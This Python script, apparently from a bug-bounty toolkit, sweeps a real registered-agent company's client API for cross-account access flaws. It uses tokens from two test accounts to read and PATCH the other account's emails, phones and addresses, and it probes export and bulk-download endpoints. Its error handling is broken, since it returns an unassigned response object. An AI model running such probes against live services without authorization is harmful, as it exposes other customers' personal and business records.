#!/usr/bin/env python3
"""SAQR session4 battery 2: NWRA v3 real-endpoint cross-account sweep.

Endpoints harvested from the real SPA bundle (nwra-spa-endpoints.txt).
Pattern: own inventory (a@, b@) -> collect real IDs -> cross-account reads
-> cross-account writes on OWN pair only. GET-first, minimal writes.
Evidence: runs/corporatetools/v3-real-endpoints.json (sanitized).
"""
import json
import sys
import time
from pathlib import Path

import requests

sys.path.insert(0, "/home/z/my-project/saqr-ai/scripts")
import nwra_mint  # noqa: E402

HANDLE = "xxssrf"
BASE = "https://accounts.northwestregisteredagent.com/api/v3/client"
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/v3-real-endpoints.json")
H = {
    "X-HackerOne-Handle": HANDLE,
    "User-Agent": "SAQR-AI endpoint battery (handle:xxssrf)",
    "Accept": "application/vnd.api+json, application/json;q=0.9",
    "Origin": "https://accounts.northwestregisteredagent.com",
}

PATHS = [
    "/account/summary", "/account/account_notification_preferences",
    "/account_access_keys", "/account_whitelisted_ips",
    "/agent_chat", "/companies", "/person", "/person_emails",
    "/person_phones", "/person_addresses", "/orders", "/invoices",
    "/payment_methods", "/client_documents", "/registrations",
    "/compliance_events", "/shopping_baskets", "/drafts", "/websites",
    "/services", "/filing-steps", "/products/filing_products",
]


def tok(label):
    res = nwra_mint.mint(label, f"secrets/nwra-{label}-cookies.json")
    if not res.get("ok"):
        raise SystemExit(f"mint failed {label}: {res}")
    return open(f"/tmp/{label}-nw-tok.txt").read().strip()


def api(method, path, token, body=None, label="", note=""):
    url = path if path.startswith("http") else BASE + path
    try:
        r = requests.request(
            method, url,
            headers={**H, "Authorization": f"Bearer {token}",
                     "Content-Type": "application/json"},
            json=body, timeout=25,
        )
        rec = {"actor": label, "method": method,
               "path": url.replace(BASE, "").split("?")[0],
               "status": r.status_code, "len": len(r.content),
               "body": r.text[:500]}
    except Exception as e:
        rec = {"actor": label, "method": method, "path": path,
               "status": "ERR", "body": str(e)[:150]}
    if note:
        rec["note"] = note
    return rec, r


def main():
    t = {"a": tok("a"), "b": tok("b")}
    tests = []
    ids = {"a": {}, "b": {}}

    # 1) own inventory on every real path
    for who in ("a", "b"):
        for p in PATHS:
            rec, r = api("GET", p, t[who], label=who, note="own")
            tests.append(rec)
            if r.status_code == 200:
                try:
                    body = r.json()
                    data = body.get("data", body.get("result", []))
                    if isinstance(data, list):
                        found = []
                        for d in data:
                            if isinstance(d, dict) and d.get("id"):
                                found.append(str(d["id"]))
                            elif isinstance(d, dict):
                                for k in ("id", "uuid", "token"):
                                    if d.get(k):
                                        found.append(str(d[k]))
                        if found:
                            ids[who][p] = found[:8]
                    elif isinstance(data, dict):
                        for k in ("id", "uuid"):
                            if data.get(k):
                                ids[who][p] = [str(data[k])]
                except Exception:
                    pass

    # 2) cross-account reads on discovered ids
    for victim, attacker in (("a", "b"), ("b", "a")):
        for p, idlist in ids[victim].items():
            if p in ("/account_access_keys", "/account_whitelisted_ips"):
                # keys/ips are account-scoped; object fetch via id path guess
                res = p.strip("/").split("/")[-1]
            else:
                res = p.strip("/")
            for rid in idlist[:3]:
                obj = f"/{res}/{rid}" if p != "/person" else f"/person/{rid}"
                rec, r = api("GET", obj, t[attacker], label=attacker,
                             note=f"cross-read vs {victim}")
                rec["owner"] = victim
                tests.append(rec)

    # 3) structural write probes (own pair): PATCH own person_email label,
    #    cross PATCH other's email (expect 403/404)
    for victim, attacker in (("a", "b"), ("b", "a")):
        for p in ("/person_emails", "/person_phones", "/person_addresses"):
            if p in ids[victim]:
                rid = ids[victim][p][0]
                rec, r = api("PATCH", f"{p}/{rid}", t[attacker],
                             body={"data": {"id": rid}},
                             label=attacker, note=f"cross-write vs {victim}")
                rec["owner"] = victim
                tests.append(rec)

    # 4) bulk/export endpoints structure (GET own only)
    for who in ("a",):
        for p in ("/invoices/export_csv", "/invoices/check_for_csv_export",
                  "/services/export_csv", "/client_documents/bulk_download"):
            rec, r = api("GET", p, t[who], label=who, note="export-struct")
            tests.append(rec)

    # 5) ActionCable handshake check (GET)
    rec, r = api("GET", "/cable", t["a"], label="a", note="cable-probe")
    tests.append(rec)

    out = {
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "handle": HANDLE,
        "own_ids": {k: {p: v[:3] for p, v in ids[k].items()} for k in ids},
        "tests": tests,
    }
    OUT.write_text(json.dumps(out, indent=1))
    s = {}
    for rec in tests:
        s[(rec.get("note", rec.get("path", "")), rec.get("status"))] = \
            s.get((rec.get("note", rec.get("path", "")), rec.get("status")), 0) + 1
    print(json.dumps({"own_ids": out["own_ids"],
                      "summary": [str(x) for x in s]}, indent=1))


if __name__ == "__main__":
    main()
